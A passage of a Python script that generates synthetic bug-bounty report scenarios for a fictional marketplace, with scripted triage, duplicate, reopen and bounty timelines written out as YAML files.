                  message=pick(['Confirmed and triaged.', 'Reproduced — triaged.', 'Triaged; the fix is being worked on.'], sid, 'tr')))
    t.append(dict(after='10m', by='team', do='severity', rating=sev))
    if RANK.index(claimed) > RANK.index(sev):
        t.append(dict(after='15m', by='team', do='comment', message=f"We've rated this {sev} rather than {claimed}: {pick(['the impact needs a logged-in victim', 'the data exposed is limited', 'it needs user interaction', 'exploitation is constrained to one account at a time'], sid, 'why')}."))
        if h(sid, 'pushback') % 3 == 0:
            t.append(dict(after=d(sid, 'pb', ['3h', '1d']), by='reporter', do='comment', message='Understood, thanks for explaining the rating.'))
    if h(sid, 'ping') % 4 == 0:
        t.append(dict(after=d(sid, 'p1', ['4d', '6d']), by='reporter', do='comment', message='Any update on this one?'))
        t.append(dict(after=d(sid, 'p2', ['5h', '1d']), by='team', do='comment', message='Fix is in review, should ship this week.'))
    t.append(dict(after=d(sid, 'a4', ['2d', '4d', '7d', '12d']), by='team', do='state', state='resolved', message=fix))
    t.append(dict(after=d(sid, 'a5', ['1h', '1d']), by='team', do='bounty', amount=BOUNTY[sev]))
    return t

def tl_nmi_then_resolved(sid, sev, fix, note, req):
    return [
        dict(after=d(sid, 'n1', ['3h', '1d']), by='team', do='state', state='needs-more-info',
             message="Thanks. We couldn't reproduce from the description — could you share the exact request and the response you got?"),
        dict(after=d(sid, 'n2', ['1d', '2d']), by='reporter', do='comment',
             message=f"Sorry about that, here is the exact request:\n\n```\n{req}\n```\n\nI ran it again today with a fresh account and it still works."),
        dict(after=d(sid, 'n3', ['4h', '1d']), by='team', do='comment', internal=True, message=note),
        dict(after='30m', by='team', do='state', state='triaged', message='Reproduced with the new details, thank you. Triaged.'),
        dict(after='10m', by='team', do='severity', rating=sev),
        dict(after=d(sid, 'n4', ['3d', '6d', '9d']), by='team', do='state', state='resolved', message=fix),
        dict(after='1d', by='team', do='bounty', amount=BOUNTY[sev]),
    ]

def tl_nmi_then_closed(sid, outcome):
    return [
        dict(after=d(sid, 'c1', ['6h', '1d']), by='team', do='state', state='needs-more-info',
             message='Could you share a working proof of concept and the impact you observed?'),
        dict(after=d(sid, 'c2', ['7d', '10d']), by='team', do='state', state=outcome,
             message='Closing as we haven\'t heard back and couldn\'t reproduce an impact. Happy to reopen with a PoC.'),
    ]

def tl_informative(sid, reason):
    t = []
    if h(sid, 'icm') % 2:
        t.append(dict(after=d(sid, 'i0', ['2h', '1d']), by='team', do='comment', message=pick(ACK, sid, 'iack')))
    t.append(dict(after=d(sid, 'i1', ['4h', '1d', '3d', '6d']), by='team', do='state', state='informative', message=reason))
    return t

def tl_na(sid, reason):
    return [dict(after=d(sid, 'na1', ['3h', '1d', '2d', '5d']), by='team', do='state', state='not-applicable', message=reason)]

def tl_dup(sid, orig_id):
    return [
        dict(after=d(sid, 'du0', ['2h', '1d', '2d']), by='team', do='comment', internal=True,
             message=f"Same root cause as {{{{report:{orig_id}}}}}."),
        dict(after='15m', by='team', do='state', state='duplicate',
             message=f"Thanks — this was already reported in {{{{report:{orig_id}}}}}, so we're closing it as a duplicate."),
    ]

def tl_spam(sid):
    return [dict(after=d(sid, 'sp', ['1h', '8h', '1d']), by='team', do='state', state='spam', message='Closing as spam.')]

# --------------------------------------------------------------------------------------------------------------------
# Reopens (2026-12-08). Teams reopen closed reports all the time, so about 8% of BRM-126+ get one, chosen by id hash.
# HackerOne allows a closed report to go back to `new` or `triaged` only (probed live, docs/hackerone-api.md), so every
# reopen is a state change to one of those two, appended after the original close.

def reopen_pass(rows, files):
    by_out = {}
    for r in rows:
        by_out.setdefault(r['outcome'], []).append(r)
    rank = lambda r: h(r['id'], 'reopen')
    want = [('resolved', 'regression', 9), ('resolved', 'twice', 2), ('informative', 'new-info', 6),
            ('duplicate', 'not-a-dup', 6), ('not-applicable', 'second-look', 4)]
    taken = set()
    for outcome, kind, n in want:
        pool = sorted((r for r in by_out.get(outcome, []) if r['id'] not in taken), key=rank)[:n]
        for r in pool:
            taken.add(r['id'])
            sid, t = r['id'], files[r['id']]['timeline']
            r['reopen'] = kind
            if kind in ('regression', 'twice'):
                rounds = 2 if kind == 'twice' else 1
                for i in range(rounds):
                    t.append(dict(after=d(sid, f'ro{i}a', ['3d', '8d', '15d']), by='reporter', do='comment',
                                  message=pick(["The fix doesn't hold: the same request works again on the current build.",
                                                'This is back. I re-tested after your release and the issue reproduces with the original steps.',
                                                'The patch only covers the web endpoint; the same call through the mobile API still works.'], sid, f'rc{i}')))
                    t.append(dict(after=d(sid, f'ro{i}b', ['2h', '1d']), by='team', do='state', state='triaged',
                                  message=pick(['Reopening: confirmed the fix was incomplete.', 'Reopened, reproduced on the current build.',
                                                'Reopening while we look at the regression.'], sid, f'rt{i}')))
                    t.append(dict(after=d(sid, f'ro{i}c', ['2d', '5d', '9d']), by='team', do='state', state='resolved',
                                  message=pick(['The follow-up fix covers the remaining path. Resolved again.',
                                                'Fixed for good this time: the check now lives in the shared handler.',
                                                'Regression fixed and covered by a test.'], sid, f'rr{i}')))
            elif kind == 'new-info':
                t.append(dict(after=d(sid, 'ni1', ['2d', '6d', '12d']), by='reporter', do='comment',
                              message='I found a way to use this against another user, not just my own account. Steps:\n\n1. Sign in as user A.\n2. Replay the request with user B\'s id.\n3. B\'s data comes back.'))
                t.append(dict(after=d(sid, 'ni2', ['4h', '1d']), by='team', do='state', state='triaged',
                              message='Reopening: with the cross-account impact this is a real issue. Thanks for following up.'))
                sev = r['severity'] if r['severity'] != 'none' else pick(['low', 'medium'], sid, 'nisev')
                t.append(dict(after='10m', by='team', do='severity', rating=sev))
                t.append(dict(after=d(sid, 'ni3', ['3d', '7d']), by='team', do='state', state='resolved', message='Fixed: the id is now checked against the session.'))
                r['outcome'], r['severity'] = 'resolved', sev
            elif kind == 'not-a-dup':
                t.append(dict(after=d(sid, 'nd1', ['1d', '3d']), by='reporter', do='comment',
                              message="I don't think this is the same issue: the earlier report is about a different endpoint, and the fix there doesn't cover this one."))
                t.append(dict(after=d(sid, 'nd2', ['5h', '1d']), by='team', do='state', state='triaged',
                              message="You're right, different root cause. Reopening as its own report."))
                sev = r['severity'] if r['severity'] != 'none' else 'medium'
                t.append(dict(after='10m', by='team', do='severity', rating=sev))
                t.append(dict(after=d(sid, 'nd3', ['4d', '8d']), by='team', do='state', state='resolved', message='Fixed separately from the earlier report.'))
                r['outcome'], r['severity'] = 'resolved', sev
                r.pop('duplicate_of', None)
            elif kind == 'second-look':
                t.append(dict(after=d(sid, 'sl1', ['1d', '4d']), by='reporter', do='comment',
                              message='Could you take another look? I believe this is in scope.'))
                t.append(dict(after=d(sid, 'sl2', ['6h', '1d']), by='team', do='state', state='new',
                              message='Reopening for a second look.'))
                t.append(dict(after=d(sid, 'sl3', ['1d', '3d']), by='team', do='state', state='not-applicable',
                              message='We had another look: this is still outside our scope, so it stays closed. Thanks for asking.'))
    return taken

# --------------------------------------------------------------------------------------------------------------------
# Plan
# --------------------------------------------------------------------------------------------------------------------
def plan():
    """A list of plan items in filing order. Duplicates always come after their original."""
    items = []
    reporters_valid = ['pro', 'pro', 'nightjar', 'quillfeather', 'beginner', 'dup-filer', 'pro', 'nightjar', 'dup-filer', 'beginner']
    # 1. Every valid instance once (original). Second pass: a second valid reading for borderline lows. Third: variants.
    for i, v in enumerate(V):
        items.append(dict(kind='valid', v=v, reporter=reporters_valid[i % len(reporters_valid)]))
    variants = ['regression after the latest release', 'mobile API', 'legacy v1 endpoint', 'B2B portal', 'gift-shop subdomain build']
    for i, v in enumerate(V):  # the same class of bug in another place: a separate root cause, separately fixed
        for k in range(2 if h(v[0], 'v3') % 3 == 0 else 1):
            where = pick(variants, v[0], 'where', k)
            items.append(dict(kind='valid', v=(f"{v[0]}-{k + 2}", f"{v[1]} ({where})") + v[2:], reporter=pick(['pro', 'nightjar', 'quillfeather', 'beginner', 'dup-filer', 'pro'], v[0], 'r2', k)))
    for i, (slug, title, asset, cwe, body, reason) in enumerate(INF):
        for k in range(3):
            items.append(dict(kind='inf', inf=INF[i], reporter=pick(['slopstorm', 'slop2', 'beginner', 'quillfeather', 'dup-filer', 'slopstorm'], slug, k), k=k))
    for i, n in enumerate(NA):
        for k in range(3):
            items.append(dict(kind='na', na=n, reporter=pick(['slopstorm', 'slop2', 'beginner', 'quillfeather'], n[0], k), k=k))
    for i, s in enumerate(SPAM):
        for k in range(2):
            items.append(dict(kind='spam', spam=s, reporter=pick(['slopstorm', 'slop2'], s[0], k), k=k))
    # interleave deterministically
    items.sort(key=lambda it: h(json.dumps({k: (v if isinstance(v, (str, int)) else str(v)) for k, v in it.items()}, sort_keys=True), 'order'))
    # beginner improves: the beginner's valid reports go to the back half, its noise to the front half
    def weight(it):
        if it['reporter'] != 'beginner':
            return 0
        return 1 if it['kind'] == 'valid' else -1
    n = len(items)
    items = [it for _, it in sorted(enumerate(items), key=lambda p: p[0] / n + 0.2 * weight(p[1]))]
    # duplicates of valid originals, inserted after their originals
    out = []
    for it in items:
        out.append(it)
    final = []
    pending = []
    for idx, it in enumerate(out):
        final.append(it)
        if it['kind'] == 'valid' and h(it['v'][0], 'hasdup') % 10 < 3:
            ndup = 1 + (h(it['v'][0], 'ndup') % 3 == 0)
            for k in range(ndup):
                pending.append((idx + 3 + 4 * k + h(it['v'][0], k) % 9, dict(kind='dup', of=it, reporter=pick(['dup-filer', 'slopstorm', 'slop2', 'quillfeather', 'dup-filer', 'beginner'], it['v'][0], 'dr', k), k=k)))
    pending.sort(key=lambda p: p[0])
    res = []
    pi = 0
    for idx, it in enumerate(final):
        res.append(it)
        while pi < len(pending) and pending[pi][0] <= idx:
            res.append(pending[pi][1]); pi += 1
    res.extend(p[1] for p in pending[pi:])
    return res

# --------------------------------------------------------------------------------------------------------------------
# Build
# --------------------------------------------------------------------------------------------------------------------
def build():
    items = plan()
    rows, files = [], {}
    ids = {}
    nmi_budget = 0
    for n, it in enumerate(items):
        sid = f"BRM-{FIRST + n:03d}"
        rep = it['reporter']
        second = rep == 'slop2'
        if it['kind'] == 'valid':
            v = it['v']; slug, title, asset, cwe, sev, req, obs, imp, fix = v
            ids[id(it)] = sid
            early = n < len(items) * 0.45
            if rep in ('slopstorm', 'slop2'):
                t, b, i, c = voice_slop(sid, title, req, obs, imp, second)
            elif rep == 'pro':
                t, b, i, c = voice_pro(sid, v, sev)
            elif rep == 'nightjar':
                t, b, i, c = voice_nightjar(sid, v, sev)
            elif rep == 'beginner':
                t, b, i, c = voice_beginner(sid, v, sev, early)
            elif rep == 'dup-filer':
                t, b, i, c = voice_dup(sid, v, sev)
            else:
                t, b, i, c = voice_quill(sid, v, sev)
            note = pick([f"Repro'd. {cwe.upper()}. Rating {sev}.", 'Repro\'d on prod with test accounts. Valid.', f'Valid, {sev}. Owner: storefront team.'], sid, 'note')
            # 5% of everything goes through needs-more-info first; vague early beginner reports are the natural home
            if (rep == 'beginner' and early) or h(sid, 'nmi') % 14 == 0:
                timeline = tl_nmi_then_resolved(sid, sev, fix, note, req)
                nmi_budget += 1
            else:
                timeline = tl_resolved(sid, sev, c, fix, note)
            row = dict(id=sid, slug=f"X-{slug}", gist=title, reporter=rep, asset=asset, weakness=cwe,
                       claimed_severity=c, outcome='resolved', severity=sev, bounty=BOUNTY[sev])
        elif it['kind'] == 'dup':
            v = it['of']['v']; slug, title, asset, cwe, sev, req, obs, imp, fix = v
            orig = ids[id(it['of'])]
            if rep in ('slopstorm', 'slop2'):
                t, b, i, c = voice_slop(sid, title, req, obs, imp, second)
            elif rep == 'beginner':
                t, b, i, c = voice_beginner(sid, v, sev, False)
            elif rep == 'dup-filer':
                t, b, i, c = voice_dup(sid, v, sev)
            else:
                t, b, i, c = voice_quill(sid, v, sev)
            timeline = tl_dup(sid, orig)
            row = dict(id=sid, slug=f"X-{slug}-dup{it['k'] + 1}", gist=f"Duplicate of {orig}: {title}", reporter=rep, asset=asset, weakness=cwe,
                       claimed_severity=c, outcome='duplicate', severity=sev, bounty=0, duplicate_of=orig)
        elif it['kind'] == 'inf':
            slug, title, asset, cwe, body, reason = it['inf']
            if rep in ('slopstorm', 'slop2'):
                t, b, i, c = voice_slop(sid, title, f"Visit {{{{base_url}}}} and observe: {body}", body, 'An attacker could exploit this to compromise users.', second)
            else:
                t = title
                b = f"Hi team,\n\n{body}\n\nSteps: open {{{{base_url}}}} and inspect the response.\n\nRecommendation: fix this as a best practice."
                i = 'Could make other attacks easier.'
                c = 'medium' if rep == 'beginner' else 'low'
            if h(sid, 'infnmi') % 10 == 0:
                timeline = tl_nmi_then_closed(sid, 'informative')
            else:
                timeline = tl_informative(sid, reason)
            row = dict(id=sid, slug=f"I-{slug}-{it['k'] + 1}", gist=title, reporter=rep, asset=asset, weakness=cwe,
                       claimed_severity=c, outcome='informative', severity='none', bounty=0)
        elif it['kind'] == 'na':
            slug, title, asset, cwe, body, reason = it['na']
            if rep in ('slopstorm', 'slop2'):
                t, b, i, c = voice_slop(sid, title, body, 'This proves the system is vulnerable.', 'Full compromise of the platform.', second)
            else:
                t = title
                b = f"Hello,\n\n{body}\n\nI think this is a security issue for Bramble Market."
                i = 'Users could be affected.'
                c = 'high' if rep == 'beginner' else 'medium'
            timeline = tl_nmi_then_closed(sid, 'not-applicable') if h(sid, 'nanmi') % 8 == 0 else tl_na(sid, reason)
            row = dict(id=sid, slug=f"N-{slug}-{it['k'] + 1}", gist=title, reporter=rep, asset=asset, weakness=cwe,
                       claimed_severity=c, outcome='not-applicable', severity='none', bounty=0)
        else:
            slug, title, body = it['spam']
            t, b, i, c = title, body, 'Contact us today.', 'critical' if h(sid, 'spc') % 2 else 'none'
            timeline = tl_spam(sid)
            row = dict(id=sid, slug=f"S-{slug}-{it['k'] + 1}", gist=title, reporter=rep, asset='web',
                       claimed_severity=c, outcome='spam', severity='none', bounty=0)
        rows.append(row)
        files[sid] = dict(id=sid, title=t, vulnerability_information=b, impact=i, timeline=timeline)
    return rows, files

# --------------------------------------------------------------------------------------------------------------------
# YAML out (hand-rolled to match the existing style: block scalars for prose)
# --------------------------------------------------------------------------------------------------------------------
def scalar(s):
    s = str(s)
    if re.fullmatch(r'[A-Za-z0-9 ._/@+-]+', s) and not re.fullmatch(r'(true|false|null|yes|no|\d+)', s, re.I) and not s.startswith(('-', ' ')) and ': ' not in s:
        return s
    return json.dumps(s, ensure_ascii=False)

def block(key, text, indent):
    pad = ' ' * indent
    lines = str(text).rstrip('\n').split('\n')
    return f"{pad}{key}: |\n" + '\n'.join((pad + '  ' + l) if l else '' for l in lines) + '\n'

def scenario_yaml(f):
    out = f"id: {f['id']}\n"
    out += f"title: {json.dumps(f['title'], ensure_ascii=False)}\n"
    out += block('vulnerability_information', f['vulnerability_information'], 0)
    out += block('impact', f['impact'], 0)
    out += 'timeline:\n'
    for st in f['timeline']:
        first = True
        for k in ('after', 'by', 'do', 'internal', 'state', 'rating', 'amount', 'message'):
            if k not in st:
                continue
            val = st[k]
            lead = '  - ' if first else '    '
            first = False
            if k == 'message' and '\n' in str(val):
                out += f"{lead}message: |\n" + '\n'.join(('      ' + l) if l else '' for l in str(val).rstrip('\n').split('\n')) + '\n'
            elif isinstance(val, bool):
                out += f"{lead}{k}: {'true' if val else 'false'}\n"
            elif isinstance(val, int):
                out += f"{lead}{k}: {val}\n"
            else:
                out += f"{lead}{k}: {scalar(val)}\n"
    return out

def index_yaml(rows):
    out = ''
    for r in rows:
        first = True
        for k in ('id', 'slug', 'gist', 'reporter', 'asset', 'weakness', 'claimed_severity', 'outcome', 'severity', 'bounty', 'duplicate_of', 'reopen'):
            if k not in r:
                continue
            lead = '- ' if first else '  '
            first = False
            out += f"{lead}{k}: {r[k] if isinstance(r[k], int) else scalar(r[k])}\n"
    return out

def main():
    rows, files = build()
    reopened = reopen_pass(rows, files)
    idx_path = os.path.join(ROOT, 'corpus', 'index.yml')
    text = open(idx_path).read()
    cut = text.find(f"- id: BRM-{FIRST:03d}\n")
    if cut != -1:
        text = text[:cut]
    if not text.endswith('\n'):
        text += '\n'
    open(idx_path, 'w').write(text + index_yaml(rows))
    sdir = os.path.join(ROOT, 'corpus', 'scenarios')
    for f in os.listdir(sdir):
        m = re.fullmatch(r'BRM-(\d+)\.yml', f)
        if m and int(m.group(1)) >= FIRST:
            os.remove(os.path.join(sdir, f))
    for sid, f in files.items():
        open(os.path.join(sdir, f"{sid}.yml"), 'w').write(scenario_yaml(f))
    from collections import Counter
    print(len(rows), 'new scenarios', f"BRM-{FIRST:03d}..{rows[-1]['id']}")
    print('outcomes', dict(Counter(r['outcome'] for r in rows)))
    print('reporters', dict(Counter(r['reporter'] for r in rows)))
    print('reopens', len(reopened), dict(Counter(r['reopen'] for r in rows if r.get('reopen'))))

if __name__ == '__main__':
    main()
